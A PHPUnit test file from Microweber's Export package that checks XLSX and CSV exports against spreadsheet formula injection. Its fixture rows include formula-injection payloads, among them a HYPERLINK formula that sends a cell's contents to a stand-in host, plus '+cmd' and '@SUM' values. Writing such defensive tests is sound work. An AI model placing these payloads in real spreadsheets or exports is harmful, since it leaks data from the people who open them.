<?php

namespace MicroweberPackages\Export\tests;

use MicroweberPackages\Core\tests\TestCase;
use MicroweberPackages\Export\Formats\CsvExport;
use MicroweberPackages\Export\Formats\Helpers\SpreadsheetFormula;
use MicroweberPackages\Export\Formats\XlsxExport;
use MicroweberPackages\Import\Formats\CsvReader;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;

class ExportFormulaInjectionTest extends TestCase
{
    private function rows()
    {
        return [
            ['id' => '1', 'name' => '=1+2', 'message' => '=HYPERLINK("http://example.test/?d="&A2,"x")'],
            ['id' => '2', 'name' => '=SUM(', 'message' => '+cmd'],
            ['id' => '3', 'name' => '@SUM(1)', 'message' => '-2+3'],
            ['id' => '4', 'name' => 'Plain text', 'message' => '-5'],
        ];
    }

    public function testXlsxExportStoresFormulasAsText()
    {
        $export = new XlsxExport();
        $export->data['formula_test_' . uniqid()] = $this->rows();
        $result = $export->start();
        $file = $result['files'][0]['filepath'];

        $sheet = IOFactory::load($file)->getActiveSheet();
        @unlink($file);

        $found = [];
        foreach ($sheet->getRowIterator() as $row) {
            foreach ($row->getCellIterator() as $cell) {
                $this->assertNotEquals(DataType::TYPE_FORMULA, $cell->getDataType(), (string) $cell->getValue());
                $found[] = $cell->getValue();
            }
        }

        // Values are kept as written, not evaluated
        $this->assertContains('=1+2', $found);
        $this->assertContains('=SUM(', $found);
        $this->assertContains('=HYPERLINK("http://example.test/?d="&A2,"x")', $found);
    }

    public function testCsvExportEscapesFormulasAndImportsBackUnchanged()
    {
        $export = new CsvExport();
        $export->data['formula_test_' . uniqid()] = $this->rows();
        $result = $export->start();
        $file = $result['files'][0]['filepath'];

        $raw = file_get_contents($file);
        $this->assertStringContainsString("'=1+2", $raw);
        $this->assertStringContainsString("'+cmd", $raw);
        $this->assertStringContainsString("'@SUM(1)", $raw);
        $this->assertStringContainsString("'-2+3", $raw);
        $this->assertStringNotContainsString("'-5", $raw);

        $reader = new CsvReader($file);
        $imported = $reader->readCsv($file);
        @unlink($file);

        $imported = array_map(function ($row) {
            // The BOM is part of the first header name
            return array_values($row);
        }, $imported);
        $this->assertEquals(array_map('array_values', $this->rows()), $imported);
    }

    public function testFormulaDetection()
    {
        $this->assertTrue(SpreadsheetFormula::isFormula('=1+1'));
        $this->assertTrue(SpreadsheetFormula::isFormula("\t=1"));
        $this->assertFalse(SpreadsheetFormula::isFormula('-5'));
        $this->assertFalse(SpreadsheetFormula::isFormula('+1.5'));
        $this->assertFalse(SpreadsheetFormula::isFormula('text'));
        $this->assertFalse(SpreadsheetFormula::isFormula(5));
        $this->assertSame("'=1", SpreadsheetFormula::escapeCsvValue('=1'));
        $this->assertSame('=1', SpreadsheetFormula::unescapeCsvValue("'=1"));
        $this->assertSame("'quoted", SpreadsheetFormula::unescapeCsvValue("'quoted"));
    }
}
